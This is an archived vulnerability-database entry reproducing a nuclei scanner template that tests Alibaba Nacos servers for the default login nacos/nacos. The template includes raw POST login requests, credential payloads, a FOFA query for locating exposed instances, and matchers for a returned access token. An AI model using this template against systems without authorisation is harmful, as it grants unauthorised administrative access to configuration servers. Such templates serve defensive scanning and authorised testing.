---
title: 'nacos-default-login: Alibaba Nacos - Default Login'
cve: ''
severity: 高危
type: ''
vendor: alibaba
product: Alibaba Nacos
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/nacos/nacos-default-login.yaml
biupoc_url: https://poc.biu.life/ti/zGctctFo0Vw8dfmWwJg4gDZK5NW3t808ZHVykSMK_0-ebijtdcvtIrXbd40c3GRGQ_Mra5ms2Ns172vfQXY0njo
references:
- https://github.com/alibaba/nacos/issues/11957
- https://nacos.io/en/docs/guide/admin/console-guide/
- https://github.com/projectdiscovery/nuclei-templates/issues/7962
- https://nacos.io/en-us/docs/auth.html
- https://www.alibabacloud.com/help/en/edas/developer-reference/manage-application-configurations
- https://github.com/alibaba/nacos/issues/11039
- https://www.sentinelone.com/vulnerability-database/cve-2021-29441/
- https://www.acunetix.com/vulnerabilities/web/alibaba-nacos-authentication-bypass-cve-2021-29441/
- https://github.com/alibaba/nacos/issues/7182
- https://www.hillstonenet.com/blog/breaking-the-mold-halting-a-hackers-code-ep-12-alibaba-nacos-authentication-bypass/
---

# nacos-default-login: Alibaba Nacos - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/zGctctFo0Vw8dfmWwJg4gDZK5NW3t808ZHVykSMK_0-ebijtdcvtIrXbd40c3GRGQ_Mra5ms2Ns172vfQXY0njo) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Alibaba Nacos
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The default username and password for Nacos are both nacos.

## PoC

```yaml
id: nacos-default-login

info:
  name: Alibaba Nacos - Default Login
  author: SleepingBag945
  severity: high
  description: |
    The default username and password for Nacos are both nacos.
  classification:
    cpe: cpe:2.3:a:alibaba:nacos:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 2
    vendor: alibaba
    product: nacos
    fofa-query: title=="Nacos"
  tags: nacos,default-login,alibaba,vuln

http:
  - raw:
      - |
        POST /v1/auth/users/login  HTTP/1.1
        Host: {{Hostname}}
        User-Agent: Nacos-Server
        Content-Type: application/x-www-form-urlencoded

        username={{username}}&password={{password}}
      - |
        POST /nacos/v1/auth/users/login  HTTP/1.1
        Host: {{Hostname}}
        User-Agent: Nacos-Server
        Content-Type: application/x-www-form-urlencoded

        username={{username}}&password={{password}}

    attack: pitchfork
    payloads:
      username:
        - nacos
      password:
        - nacos
    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"accessToken":'
          - '"username":'
        condition: and

      - type: word
        part: header
        words:
          - 'application/json'

      - type: status
        status:
          - 200
# digest: 490a004630440220662ec8fc8113d2b6fd41aca71d78b7be142b0dabf7c4ea4f040263d24f8e4d290220759a447b3e47b230eecbd60df50cb5adc44fdb4ebe30e93d539317879b317dd3:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_nacos-default-login-alibaba-nacos-default-login.yaml`](../../pocs/2025/2025_nacos-default-login-alibaba-nacos-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/nacos/nacos-default-login.yaml
- https://github.com/alibaba/nacos/issues/11957
- https://nacos.io/en/docs/guide/admin/console-guide/
- https://github.com/projectdiscovery/nuclei-templates/issues/7962
- https://nacos.io/en-us/docs/auth.html
- https://www.alibabacloud.com/help/en/edas/developer-reference/manage-application-configurations
- https://github.com/alibaba/nacos/issues/11039
- https://www.sentinelone.com/vulnerability-database/cve-2021-29441/
- https://www.acunetix.com/vulnerabilities/web/alibaba-nacos-authentication-bypass-cve-2021-29441/
- https://github.com/alibaba/nacos/issues/7182
- https://www.hillstonenet.com/blog/breaking-the-mold-halting-a-hackers-code-ep-12-alibaba-nacos-authentication-bypass/
